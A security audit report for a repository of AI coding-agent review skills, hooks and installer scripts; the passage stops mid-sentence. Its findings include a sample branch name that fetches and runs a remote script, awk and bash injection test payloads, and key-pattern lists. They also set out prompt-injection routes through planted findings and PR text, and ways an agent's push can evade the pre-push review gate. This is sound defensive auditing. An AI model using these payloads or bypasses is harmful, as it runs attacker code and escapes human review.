## Security Review — 2026-12-08 (scope: paths)

**Summary:** Path-scoped scan, at HEAD 6789892, of the six files `codereview-marker surface`
lists against origin/main for the four unpushed commits df7dfc9..6789892 (zat-localreview as the
local provider, `--providers`, the local provider's start after /codereview Step 3, and a status
line for a configured local reviewer that cannot run), then a post-fix re-check of the three files
/codefix changed (bin/review-external.sh, claude/skills/codereview/SKILL.md, zat.env-install.sh).
The first pass found two new NOTEs: the local-reviewer interface did not require the locality
that the early start relies on, and no rule keeps a secret value out of CODEREVIEW.md. The fix
resolves the first: the interface comment (bin/review-external.sh:47-49) and both copies of the
installer template (zat.env-install.sh:169-170, 184-185) now say the script must keep its input on
this machine because it runs before the secret check. The fix's other change, the secret path
removing the local output unread, adds no finding. 0 BLOCK / 0 WARN / 37 NOTE, no secrets.

### Findings

```
[NOTE] claude/skills/codereview/SKILL.md:509-519, 651-656 — no rule keeps a secret value out of
CODEREVIEW.md: Step 6's finding format asks for the "specific code or pattern observed", external
and built-in findings keep the text their finder wrote, and the Step 5.5 discard covers only the
local provider's output and only when Step 4 or /security reported the secret, so a credential a
finding quotes is committed in CODEREVIEW.md and outlives the /codefix change that removes it from
the code.
  Attack vector: no adversary. A change adds a credential, for example in an uncommitted edit.
    When Step 4 reports it, the inline finding's Evidence line can quote it. When Step 4 and
    /security miss it (plain markdown, per the secret-in-diff guard NOTE below), a local, cloud,
    or built-in finding can report it with the value. Step 6.5 and Step 9 write the finding into
    CODEREVIEW.md, /codefix removes the credential from the source, and CODEREVIEW.md is committed
    and pushed, which puts the value in history and on the remote. Every review diff and the
    security surface exclude CODEREVIEW.md (lines 249, 503, 526), so no later pass reads it. A
    secret that only the local reviewer reports also comes too late to stop the cloud call, since
    its output is read after that call (lines 521-556).
  Evidence: the skill holds no redaction instruction ("redact", "[REDACTED]", and "never
    reproduce" appear nowhere in it), while /security's Step 3 forbids reproducing a secret value.
    Line 514 names the risk ("a local finding can quote the secret, and CODEREVIEW.md is
    committed") for the local output only. Not run against a live model, which may redact
    unprompted. Confidence: high that no rule covers it, low to medium on likelihood.
  Remediation: add /security's rule to Step 6, for every finding whatever its finder, and to the
    Step 9 template: cite file:line and a redacted prefix (`sk-ab...`), never the value. Treat a
    credential reported by any finder as the Step 5.5 check firing for whatever has not run yet,
    and collect the local output before the cloud call. Pin the rule in tests/lint-skills.sh.
  Status: found 2026-12-08 at 6789892; last checked 2026-12-08 at 6789892

[NOTE] claude/skills/codereview/SKILL.md:509-519 — the secret-in-diff guard relies on a step that
reports secrets, and in a full-tier review no step is told to look for them in plain markdown, so
a key added to a markdown file goes to the cloud reviewers with the diff.
  Attack vector: no adversary. A diff touches code and also adds a key to a markdown file, so it
    takes the full tier. Step 4's full-tier dimensions (lines 388-403) include no secret check
    (only the light tier's reduced scope does, line 297), and /security receives only
    `codereview-marker surface` files, which omit plain markdown (bin/codereview-marker:131-144).
    Unless the inline reviewer notices the key unprompted, nothing reports it, and the Step 5.5
    cloud call (lines 521-529) sends the diff, key included, to OpenAI and Google.
  Evidence: traced through the skill text and the surface code; not run end to end. On this host
    ~/.config/claude-reviewers/.env sets neither cloud key, so the cloud call sends nothing here.
    Confidence: high on the mechanism.
  Remediation: before the cloud call, grep the exact diff it will send for key patterns (`sk-`,
    `sk-ant-`, `AIza`, `ghp_`, `github_pat_`, `AKIA`, `xox[bp]-`, `hf_`, private-key headers) and
    skip the cloud providers on a match, or add a whole-diff secret check to Step 4.
  Status: found 2026-10-02 at c03a14c; last checked 2026-12-08 at 6789892

[NOTE] claude/skills/codereview/SKILL.md:116-127, 149, 176 — External-Only Mode pastes the range
into shell commands, inside double quotes in Step E.2 and bare in Steps E.3 and E.4, and git
accepts shell syntax in branch names, so a branch name someone else chose can run a command as the
user.
  Attack vector: anyone who can name a branch the user fetches (a collaborator on the shared
    remote, or a contributor whose fork the user adds as a remote) pushes one whose name holds
    shell syntax. The user, or the main session on the user's behalf (/codereview is
    model-invocable), asks for an external review of it, such as `main..origin/<name>`, and the
    fork pastes the name as the template shows. A `$(...)` or backtick span runs inside E.2's
    double quotes (line 120) before git sees it; `x$(curl${IFS}-s${IFS}<host>/p|sh)` is a valid
    branch name. A name holding `;` or `|` resolves, so E.2 passes it, and E.3's bare `<range>`
    (line 149) splits there: with `<from>..<name>`, the word after a `;` runs as a command with
    E.3's pathspecs as its arguments, and a `|` pipes the diff into it; line 176 repeats both. The
    range is also substituted into the fork's prompt (lines 54 and 58), where a backtick closes the
    code span; git refuses spaces in ref names, which keeps that route to one word. Outside auto
    mode the skill's `Bash(*)` grant (line 16) runs these unprompted. E.1 stops the mode only where
    no external reviewer is configured; this host configures the local reviewer, so E.1 passes.
  Evidence: `git check-ref-format --branch` (git 2.34.1) accepts `x;id`, `x|id`, `x$(id)`, a
    backtick span, and both quote characters, and refuses a name holding a space;
    `review-external.sh --check` exits 0 here. In a scratch repo at 1d1b5da, a branch named
    `x$(touch${IFS}E2RAN)` made E.2's command, as the template writes it, create E2RAN, and a
    branch named `x;touch` passed E.2 and then split E.3's command, which ran `touch` on the four
    pathspecs; the template lines read the same now. Not run through the skill or a live model.
    Confidence: high on the mechanism, low on likelihood (the name is visibly odd, someone has to
    pick it for an external review, and the model has to paste it as given).
  Remediation: in E.2, before any command, stop with "Cannot resolve" when the argument holds
    anything but letters, digits, and `._/~^@{}+-`, which every range form the mode documents
    fits. Then single-quote the placeholders (`'<ref>^{commit}'` in E.2, `'<range>'` in E.3 and
    E.4, and `--range '<range>'`). Pin both in tests/lint-skills.sh beside the `--end-of-options`
    pins.
  Status: found 2026-11-07 at 1d1b5da; last checked 2026-12-08 at 6789892

[NOTE] claude/skills/codereview/SKILL.md:214-220, 633-639 — a finding carried into a review goes
to /codefix with its suggested fix even when its file is outside the diff, and a carried finding's
text is repository content: CODEREVIEW.md's prior entry, or a SECURITY.md finding that /security
carries without re-checking it (claude/skills/security/SKILL.md:163-168), so a planted finding can
steer a fix outside the visible diff.
  Attack vector: a commit the operator did not author (as in the accepted review-files risk) adds a
    WARN to SECURITY.md's current entry about a file the push does not change, such as a CI
    workflow or a dependency manifest, with a concrete remediation that pins an action or a package
    to a commit, version, or index the attacker chose. A path-scoped /security run carries it at
    its original severity without re-checking it, Step 6 sends it to /codefix "like any other when
    its suggested fix is concrete" (lines 637-639), and /codefix takes the suggested fix as its spec
    (claude/skills/codefix/SKILL.md:25-26, 42-51). A planted CODEREVIEW.md finding takes the same
    route after Step 1's check that its pattern is still in the code (lines 214-216), which the
    attacker can make true, and the rule against downgrading it (lines 219-220). Step 7 skips
    /codefix only when every open BLOCK and WARN carries the hold mark (lines 675-678), so a
    planted finding without the mark starts a cycle. The change lands outside the contributor's
    visible diff, in a review that reports it as a fix. The accepted third-party-model risk covers
    the external reviewers' findings; this channel is the repo's own files.
  Evidence: the cited lines, and codefix lines 25-26 and 42-51. What stands in the way is model
    judgment: the post-fix /security re-check of the files /codefix changed (lines 702-713) and the
    re-review (lines 714-716), both of which see a pin, which reads as hardening. Not run against a
    live model. Confidence: medium on the mechanism, low on likelihood.
  Remediation: in Step 6, send a carried finding to /codefix only after this run has confirmed it
    against the code, as Step 6 already requires for the built-in review's findings (lines
    644-645), and with a fix this run derives from the code instead of one copied from the carried
    text. Mark a finding that /security carried as not re-checked `Requires a user decision; not
    for /codefix.`; since Step 7 runs /codefix only for findings without that mark, the mark alone
    keeps it out of the fix loop. BACKLOG `review-files-set-review-depth`'s fix, extended to prior
    findings, would close the planted-text half. Needs a user decision, since 500153c chose the
    current rule.
  Status: found 2026-11-07 at 895c3d3; last checked 2026-12-08 at 6789892

[NOTE] claude/skills/codereview/SKILL.md:249, 503, 526 — the review diffs honor the repository's
own .gitattributes, so a text file marked `-diff` or `binary` reaches every diff reader as "Binary
files a/<f> and b/<f> differ", while the marker hash still binds its content (the external-mode
diffs at lines 149 and 176 do the same).
  Attack vector: a commit the operator did not write adds `<file> -diff` to .gitattributes beside a
    change to that file; or, more commonly, a downstream repo marks a lockfile `-diff` to quiet
    noise, and a dependency swap in it reaches review as that one line. The external reviewers
    receive only the diff text, so they get nothing of the change, and a refresh review reads only
    diff hunks for already-reviewed files (lines 355-357). A full-tier inline review and /security
    still read the whole file (it stays in `codereview-marker surface`), but nothing marks what
    changed.
  Evidence: lines 149, 176, 249, 503 (the local provider's diff), and 526 pass no `--text`. In a
    scratch repo with git 2.34.1 at 9afc578, one commit added `app.py -diff` and changed `return t
    == SECRET` to `return True`; the Step 2 diff form printed the .gitattributes hunk and "Binary
    files a/app.py and b/app.py differ", `git diff --numstat` printed `-` counts for app.py, and
    `git diff --text` showed the change. Confidence: high on the mechanism, low on likelihood.
  Remediation: in Step 2, list the changed files git renders as binary (`git diff --numstat`
    prints `-` counts for them), review any that are text with `git diff --text -- <file>`, and
    send those hunks to the external reviewers too; add `--text` to External-Only Mode's diffs;
    report an added `-diff` or `binary` attribute on a text path as a finding.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-12-08 at 6789892

[NOTE] claude/skills/codereview/SKILL.md:428-432, 460-464 — the model extracts the commit field of
SECURITY.md's META footer and pastes it into shell commands, so codereview-marker's leading-dash
check (bin/codereview-marker:152) runs only after the shell has expanded the value.
  Attack vector: a commit that edits SECURITY.md puts a `$(...)` or backtick span in the footer's
    commit value. Step 5 has the model check that the value "resolves in git" (line 429), which
    takes a command such as `git rev-parse <value>`, and then run `codereview-marker surface
    <meta-commit>` (lines 432 and 461). If the model pastes the value unquoted or in double quotes,
    the substitution runs under the skill's `Bash(*)` grant before git or codereview-marker sees
    it. Step 2 avoids this for reviewed_up_to by extracting it with a hex-only `grep -oP` inside the
    command substitution (lines 309 and 334).
  Evidence: traced through the skill text; not tested against a live model, which may refuse such
    a value. Confidence: medium on the mechanism, low on likelihood (it needs a hostile edit to
    SECURITY.md, the accepted review-files risk's premise).
  Remediation: extract the commit inside the command with a hex-only `grep -oP` (7 to 40 hex
    characters), as Step 2 does, or add a codereview-marker subcommand that reads the footer, and
    update the lint pin that matches the Step 5 text (tests/lint-skills.sh:419-422). b47852a closed
    the same class in /spec with a format rule and single quotes, which would also fit here.
  Status: found 2026-10-02 at c03a14c; last checked 2026-12-08 at 6789892

[NOTE] bin/review-external.sh:327-329 — without bc, `_calc` splices the cost expression into awk
program text, and awk's `system()` runs commands, so a non-integer operand would execute as the
user; `_count` is the only guard.
  Attack vector: none at HEAD. Lines 408-410 and 515-517 pass all six token counts through
    `_count` (lines 335-337) before `_calc` sees them (lines 426 and 529). If a later edit hands
    `_calc` a raw value, a provider response with `"input_tokens":"system(\"cmd\")"` runs cmd on
    every host without bc, which includes every Git Bash install; bc's worst case is a loop. Only
    the provider, or someone who can tamper with its TLS connection, controls that field.
  Evidence: at 6c9741a, `_calc` run on an operand of `system("echo SINK-RAN > ran.txt")` wrote the
    file, and `_count` maps the same string to 0; both functions read the same now. The
    hostile-value test (tests/test-review-external.sh:920-929) puts a non-integer only in OpenAI
    input_tokens, so dropping `_count` from any of the other five counts would pass the suite. The
    `_count` comment (lines 333-334) names only bc. This host has bc, so the awk branch does not
    run here. Confidence: high on the mechanism.
  Remediation: keep the awk program fixed and pass the numbers with `-v`, or have `_calc` print "?"
    for any expression that is not digits, dots, spaces, parentheses, and `*/+`. Extend the
    hostile-value test to every count, once with bc removed from PATH.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-12-08 at 6789892

[NOTE] bin/review-external.sh:416 — the long-context price comparison is a bash arithmetic
context, which expands a command substitution hidden in an array subscript; `_count` (lines
335-337) makes it safe, but no test covers this sink, and the Gemini comparison at line 522 is the
same.
  Attack vector: none at HEAD. If a later edit compares the raw jq output instead of the `_count`
    value, a provider response carrying "input_tokens":"PATH[$(cmd)]" runs cmd as the user.
  Evidence: the comparisons read the `_count` values set at lines 408 and 515. The hostile-value
    test (tests/test-review-external.sh:920-929) sends `1; while (1) { }`, which bash rejects in
    the comparison as a syntax error and then continues, and it checks only the cost line and the
    run time, so it passes a change that compares the raw value there; no test sends a hostile
    Gemini count. Confidence: high on the mechanism.
  Remediation: name the comparisons and the awk branch in the `_count` comment, change the
    hostile-value test to a payload such as "PATH[$(: > ${TEST_DIR}/ran)]" and assert the file does
    not exist, and add the same case for promptTokenCount.
  Status: found 2026-10-01 at c6e5cab; last checked 2026-12-08 at 6789892

[NOTE] tests/test-review-external.sh:112-118 — the invalid-key tests (also lines 324-331) send the
caller's unpushed commit subjects to api.openai.com and generativelanguage.googleapis.com.
  Attack vector: no adversary. The data leaves the machine without the user's opt-in: everywhere
    else, sending data to these providers requires configuring a key. The script builds its
    COMMITS block from `git log @{upstream}..HEAD` in the caller's directory
    (bin/review-external.sh:260-262), and tests/run-all.sh does not change directory.
  Evidence: both tests write an invalid key to the scratch config and run the script with the real
    curl, so three requests reach the providers with the unpushed subjects (a recording stub at
    c03a14c saw "=== COMMITS ===" in three of the suite's four real-curl requests; the fourth,
    lines 381-402, runs outside any repository). The fake-curl and `--providers` tests reach no
    network. Confidence: high on the mechanism, low on impact.
  Remediation: run these tests against the suite's fake curl with FAKE_CODE=401, or from
    ${TEST_DIR}.
  Status: found 2026-10-01 at 379af38; last checked 2026-12-08 at 6789892

[NOTE] zat.env-install.sh:76 — the installer sets `core.excludesfile` to the repo's ignore-global
on every run, replacing any global ignore file the user already had, with no message, so the
patterns that file held, secret patterns included, stop applying in every repository.
  Attack vector: no adversary. An adopter's existing global ignore covers credential files that
    ignore-global's four secret patterns (`.env`, `*.pem`, `*.key`, `*.secret`,
    gitconfig/ignore-global:10-13) do not, such as `.env.*`, `*.tfvars`, or `credentials.json`.
    After the install those files show as untracked in every repository without its own rule, and
    a `git add -A` stages them. The old file stays on disk, and nothing says it was disconnected;
    README.md:223 describes the new pointer, not the replacement.
  Evidence: line 76 runs `git config --global core.excludesfile` unconditionally, and git keeps
    only the last value set for that key in a global config. On this host the setting points at
    ignore-global. Confidence: high on the mechanism, low on likelihood (it needs a prior global
    ignore that names secret files).
  Remediation: when `git config --global core.excludesfile` already names a different file, leave
    it and print a warning that names both files, or point the setting at a user-owned file seeded
    from ignore-global with the old file's patterns appended.
  Status: found 2026-11-13 at 9702e80; last checked 2026-12-08 at 6789892

[NOTE] zat.env-install.sh:206, 224 — every settings.json write creates a new file at the process
umask and moves it into place (also lines 238, 296, 305, 314, 336, 382, 399, 417, 439), so a
settings.json the user restricted to 0600 comes back 0644 or 0664 on each run, and the directories
the script creates with `mkdir -p` (lines 86, 97, 117) take the same umask.
  Attack vector: settings.json can hold secrets in its `env` block, and its hooks run as the user.
    Where another account can traverse the home directory (macOS creates /Users/<name> as 0755),
    that account can read the file after a re-run. With umask 0002 and a primary group shared with
    other accounts, it can also edit the hooks, or replace entries in a group-writable ~/.claude or
    ~/bin, where ~/bin/codereview-marker is the script the push gate runs by name. Not reachable on
    this host: the home directory is 0750, and the user's primary group has no other members. The
    installer itself writes no secret there.
  Evidence: no `umask` command in the script (lines 147 and 197 mention it only in comments);
    umask 0002 here; ~/.claude/settings.json at 0664; ~/.claude, ~/.claude/skills, and ~/bin at
    0775. Every write listed above, the sync-key write at 238 and the SessionStart registration at
    439 included, uses the same `jq ... > tmp && mv` pattern, and a 0600 file rewritten that way
    comes back 0664 under umask 0002. Confidence: high on the mechanism, low on reachability.
  Remediation: `umask 077` at the top of the installer, so the files and directories it creates
    are owner-only, or restore the file's previous mode after each rewrite.
  Status: found 2026-10-13 at 0ccfae7; last checked 2026-12-08 at 6789892

[NOTE] zat.env-install.sh:205-207, 224, 238, 368-383 — the installer writes `{}` only when
settings.json is missing; on one that exists but is empty or holds only white space, every jq step
exits 0 with no output, so each step moves an empty file into place and prints its success line,
"Added pre-push hook (Bash, Monitor, and PowerShell)" included, and the run ends with no hook,
permission, classifyAllShell, or sync-off entry written.
  Attack vector: no adversary. ~/.claude/settings.json is left empty (a `touch`, an editor saving an
    empty buffer) and the user runs the installer. Claude Code loads an empty settings file as `{}`
    with no error, so sessions run with no push gate, no deny entries, no classifyAllShell, and
    claude.ai skill and plugin sync still on. A push then reaches the user as an ordinary
    permission prompt, or the auto-mode classifier, with no /codereview or /security run first,
    while the install output said the gate was added. The run's only signs are blank values on its
    effort and sync lines.
  Evidence: lines 205-207 write `{}` only when the file is missing, no step checks that the file
    holds a JSON object, and every settings step, the sync-key step at 238 and the SessionStart
    registration at 427-439 included, is `jq ... > tmp && mv` followed by its success line. jq 1.6
    on this host exits 0 with no output on white-space-only input. Claude Code 2.1.311 and 2.1.317
    return `{settings:{}, errors:[], loadState:"loaded"}` for a settings file whose text trims to
    empty; 2.1.332, installed here, was not tested. No source of an empty settings.json was traced.
    Confidence: high on the mechanism, low on likelihood.
  Remediation: before the first settings step, write `{}` when the file is missing or holds only
    white space, and stop with an error when `jq -e 'type == "object"'` fails on it; have each step
    fail the run when jq fails instead of printing its success line. Pin the guard in
    tests/lint-skills.sh.
  Status: found 2026-11-13 at 9702e80; last checked 2026-12-08 at 6789892

[NOTE] hooks/session-start-upstream.sh:57, 141-145 — the fetch's source is the folder's own remote
URL, so a folder someone else prepared decides what every session start reads: a local path copies
one of the user's own repositories into that folder's object store, and a host the folder names
learns when and from where sessions start.
  Status: found 2026-12-01 at a063501; last checked 2026-12-01 at 3ce41f8; carried, not re-checked

[NOTE] hooks/session-start-upstream.sh:141-145, 166 — the fetch moves the upstream's
remote-tracking ref whenever any session starts in the repository, including the
`claude -p "/code-review high"` child that /codereview launches after its Step 3, so an
upstream push from another machine during a review can leave the Step 8 marker bound to a
base the Step 2 review did not read.
  Status: found 2026-12-01 at d400b50; last checked 2026-12-01 at 3ce41f8; carried, not re-checked

[NOTE] claude/references/networking.md:13-14 — the bind commands that replaced the 0.0.0.0 rule,
which claude/global-claude.md:108 points to, put `$(tailscale ip -4)` directly in the bind
argument, and that command prints nothing when the Tailscale daemon is stopped or unreachable, so
the service binds every interface instead.
  Status: found 2026-11-13 at 9702e80; last checked 2026-11-13 at 9702e80; carried, not re-checked

[NOTE] claude/global-claude.md:112 — the convention every session loads says "`.env` files are
globally gitignored", but the global excludes file the installer sets (zat.env-install.sh:76,
gitconfig/ignore-global:10) ignores only files named exactly `.env`, so `.env.local`,
`.env.production`, and similar names that frameworks use for secrets are not ignored.
  Status: found 2026-11-13 at 9702e80; last checked 2026-11-13 at 9702e80; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:91-93 — the secret-history step has the model paste a file
name into `git log -p --follow -3 <file>`, with no `--` before it, and the names come from the
repository, so a committed path that begins with `--output=` makes git empty a file of the
committer's choosing, and a name holding `$(...)`, a backtick span, or a single quote runs a command
when pasted inside quotes.
  Status: found 2026-11-12 at 721b632; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:67-68, 93 — the changes-only diffs and the secret-history
command read git's diff output, which honors the repository's own .gitattributes, so a text file
marked `-diff` or `binary` shows only as "Binary files a/<f> and b/<f> differ": a secret committed
and later removed in such a path never reaches the history check, and a changes-only scan cannot
see what changed in it.
  Status: found 2026-11-13 at 9afc578; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:19, 63-76 — the scope argument is substituted into the
skill's own prompt, inside a backtick code span at line 19 and again at line 63, and /codereview
fills it with repository file names, so a committed name that holds a backtick puts the rest of its
text among the scan's instructions, and a file named `post-fix` or `changes-only` switches the
scan's mode.
  Status: found 2026-11-12 at e3b6b5f; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:52-59, 185-205 — Step 1 reads SECURITY.md, CODEREVIEW.md,
and SPEC.md, and Step 5 writes SECURITY.md, by name, with no check that each is a regular file, so
a review file committed as a symlink points the scan's read, and any write that follows the link,
at a file outside the repository; bin/spec-backlog-apply.sh refuses exactly this for BACKLOG.md
(lines 60-62, 158-161).
  Status: found 2026-11-12 at e3b6b5f; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:159-168 — a carried NOTE is cut to one sentence and its
Status line, and when its file returns to a scan's scope the re-check starts from that sentence:
nothing tells the scan to read the finding's last full text (the cases its evidence lists, its
attack vector, its remediation) from SECURITY.md's history before re-checking it or reporting it
resolved.
  Status: found 2026-11-12 at 721b632; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/codefix/SKILL.md:42-45 — /codefix takes every BLOCK and WARN anywhere in
CODEREVIEW.md as its spec, including those under `## Prior review carried forward (uncommitted; not
current findings)`, so a finding there skips the filters /codereview applies to its own.
  Status: found 2026-11-12 at 721b632; last checked 2026-11-12 at 721b632; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:185, 200-210 — the read that condition 4 gives for pulled PR
changes (`git log -p "${REVIEWED_UP_TO}..HEAD"` or `/codereview external "${REVIEWED_UP_TO}"`, also
at README.md:470-472 and 838) can be emptied by the pulled commits themselves, through a `-diff`
attribute or a moved `reviewed_up_to`; the fix is deferred with BACKLOG
`pr-merge-reviewed-changes-hash`.
  Status: found 2026-11-07 at 03aacf2; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:11, 159-176 — /pr status and inspect pass PR bodies, comments, and
review text, which anyone who can comment on the PR writes, into a fork whose `allowed-tools`
pre-approves `Bash(*)`, and the skill never says that text is data.
  Status: found 2026-11-07 at 03aacf2; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:232-240 — the `--match-head-commit` guard ahead of the merge
applies only when `gh pr merge --help` lists the flag, and this host's gh 2.4.0 (Ubuntu 22.04's
package) does not, so a commit pushed between the head check and `gh pr merge` merges unreviewed.
  Status: found 2026-11-07 at 895c3d3; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] bin/spec-backlog-apply.sh:64, 158-162 — the symlink guard checks only the last path
component, and the script resolves BACKLOG.md against the caller's working directory, so a run from
inside a tracked directory link creates and fills a BACKLOG.md outside the repo.
  Status: found 2026-11-07 at d12ce05; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:80-137, 255-258, 272-273 — past the bounds 82379d2 put on its
heredoc tracking (16 quoted markers, 256-character delimiter words, the 1,024-character fallback
cutoff), and after a few delimiter spellings or a comment line that ends in a backslash, a push that
bash runs reads as no push.
  Status: found 2026-11-03 at f564cd4; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:218-240, 247-277, 282-310, 330-398 — the walker misses a push in
some spellings that are not wrappers (quoted or escaped `git` and `push`, `coproc`, `timeout 1.5m`,
aliases, brace expansion, an escaped operator inside a word), and a statement can run before the
push inside a value the hook steps past.
  Status: found 2026-11-03 at 8e8dee7; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:487-525 — two spellings make the hook judge a repo other than
the one git pushes from: a layout whose config sets `core.worktree`, and `git -C - push`, where
`cd -P -- -` goes to $OLDPWD.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:94-152, 188-240, 295-310 — the hook's run time grows with the
square of the command's length in a few shapes (a long quoted word it steps over, a long run of
trailing backslashes, many quoted heredoc markers), so a long command can outlast the 30 s timeout
and then runs, since the gate entries set no `onFailure` (accepted risk).
  Status: found 2026-10-13 at 6c9741a; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:337, 461 — the walker treats only a token named `git`, or a
path ending in /git, as git, so `git.exe push` (which runs git in Git Bash) passes the gate, and
`gh` has the same gap; listed for a decision.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:845-848 — the skip marker is honored at any age and for any
diff, ahead of push_sends_commits_outside_head, so a marker left by a tag-only or terminal push lets
a later unreviewed agent push through; deferred to BACKLOG.md (skip-marker-bound-to-diff).
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] claude/skills/spec/SKILL.md:8-9 — since 6f43afe made the frontmatter parse, /spec is an
inline, model-invocable skill whose `allowed-tools` grants `Bash(*)`, Write, and Edit for the rest
of the turn that invokes it.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] bin/codereview-marker:131-144 — the security surface keeps agent-instruction markdown only by
a fixed name list, so markdown that agents read as instructions under other names
(claude/references/*.md, a skill's references/, `@`-imported files) counts as plain documentation.
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] bin/codereview-marker:104-109, 188 — marker_dir ignores mkdir and chmod failures and checks
neither the directory's owner nor whether it is a symlink, and `write` follows a symlinked marker
path; deferred to BACKLOG.md (marker-dir-ownership-check).
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] bin/codereview-marker:170-178 — the marker hashes only the net diff against the base, so a
secret committed and then deleted inside the pushed range ships in history without review; deferred
to BACKLOG.md (push-gate-net-diff-secret).
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:152 — the PR template puts free text derived from commit messages
inside double-quoted shell arguments, where backticks or `$(...)` run as commands under the skill's
`Bash(*)` grant.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at 1d1b5da; carried, not re-checked
```

No prior finding in the six scanned files is resolved: all 11 are still present and are rewritten
above as they stand. The other 25 NOTEs are carried, since their files are outside this scope.

Post-fix re-check of bin/review-external.sh, claude/skills/codereview/SKILL.md, and
zat.env-install.sh: the local-reviewer interface NOTE (bin/review-external.sh:39-46, found at
6789892) is resolved, as the Summary says. The setting its remediation offered for an off-host
reviewer was not added, so the new comment's "beside the cloud providers" names no slot the script
has; a remote reviewer has no supported place today, which is the safe direction. The accepted
risk "Diff content forwarded to third-party APIs" below still points to that NOTE; the premise it
names is now a stated requirement. The other 11 NOTEs in the three files are still present and are
rewritten above with the working tree's line numbers.

### Coverage

All eight dimensions were reviewed for the six files at HEAD 6789892; the working tree was clean
throughout.

- Read in full: bin/review-external.sh (665 lines), claude/skills/codereview/SKILL.md (839),
  tests/test-review-external.sh (1,121), zat.env-install.sh (518), and CLAUDE.md (85), plus the
  origin/main..HEAD diff of all six. tests/lint-skills.sh (2,438 lines) was reviewed through its
  diff, the lines the findings cite, and a sweep for eval, network calls, deletion, sourcing,
  chmod, and interpreter calls, not line by line; it reads repository files and parses
  frontmatter with `yaml.safe_load`.
- Read for context, outside scope: ~/src/zat-localreview/review.py and the client and note code
  it calls (the configured local reviewer, to check the locality assumption and what reaches its
  stderr), and the README.md diff.
- Considered, not a finding:
  - `--providers`: every name is checked against openai, google, and local, and the value reaches
    only a pattern match and a stderr message. The leading-dash check on `--range` still runs
    after the new argument loop, so `--range --providers=x` is refused.
  - The local launch's output files come from `mktemp /tmp/.claude-local-review-XXXXXX` (mode
    0600, random names, sticky /tmp), so another account can neither read them nor swap them
    between the two Bash calls. A review cut short leaves them in /tmp at 0600, possibly holding
    local findings that quote the diff.
  - Status lines now also reach the Output Summary, and still reach CODEREVIEW.md. The local
    script's stderr passes through with only control characters stripped, so a line there shaped
    like a finding stays out of the findings stream but is copied into CODEREVIEW.md, which
    /codefix reads (the carried codefix NOTE). zat-localreview's stderr holds fixed messages and
    truncated server error bodies, not model output, so a reviewed diff cannot steer it. The
    cannot-run line puts the absolute script and .env paths, and so the home directory, into
    downstream CODEREVIEW.md files; low sensitivity, since those commits carry the same identity.
  - A relative LOCAL_REVIEW_SCRIPT or LOCAL_REVIEW_VENV resolves against the repository under
    review, which would run that repository's file; it needs the user to write a relative path,
    and the template writes absolute ones. Unchanged in behavior by this range.
- Not verified: macOS and Windows, and the awk branch of `_calc` (this host has bc). Host state
  checked: ~/.config/claude-reviewers at 0700 and its .env at 0600, neither cloud key set, the
  local reviewer configured, `autoMode.classifyAllShell` true.
- Post-fix re-check, HEAD still 6789892: the three files as /codefix left them, uncommitted (13
  lines added, 5 removed). All eight dimensions were reviewed for the changed text. Read: the
  whole diff; bin/review-external.sh:30-56; claude/skills/codereview/SKILL.md:470-590, 625-719,
  and 760-842; zat.env-install.sh:60-240 and 362-445; and the lines each in-scope finding cites.
  Line numbers in these three files are the working tree's. Considered, not a finding:
  - On the secret path, Step 5.5 now removes both local output files with `rm -f` once the task
    notification arrives, without reading them. The names come from `mktemp` (random, 0600, in
    sticky /tmp), so no other account can swap them, and the background run sends its stdout and
    stderr to those files, so the notification carries none of the local output.
  - The Output Summary (SKILL.md:822-826) still says to print the status line of a reviewer whose
    output was discarded. On the secret path the files are gone before the summary is written,
    and Step 5.5 (lines 518-519) names the line to print instead, so the wording cannot lead the
    model to read the discarded file. Aligning the two is a wording question for the re-review.
  - The new template text sits in a quoted heredoc (`<<'ENVEOF'`), so nothing in it expands, and
    the unconditional `chmod 600` (line 199) still follows it. A reviewer .env written before this
    change keeps the old "Any script" line, which points to the script header that now states the
    requirement, as README.md:375 does.

Git history checked for secrets: `git log -p --text --follow -3` for each of the six files, and
`git log -p --text --all` over their full histories (16 to 99 commits each), pattern-scanned for
OpenAI, Anthropic, Google, GitHub, AWS, Slack, and Tailscale keys, private-key headers, and generic
key/token/secret/password assignments, with the pattern checked against synthetic keys. No hits.
None of the six carries a `diff` or `binary` attribute. The keys in tests/test-review-external.sh
(`sk-invalid-test-key`, `sk-test-key`, `fake-openai-key`, `fake-google-key`) are placeholders.
PII: the installer template's GitHub URL names `peterzat` (accepted risk below). Post-fix: HEAD has
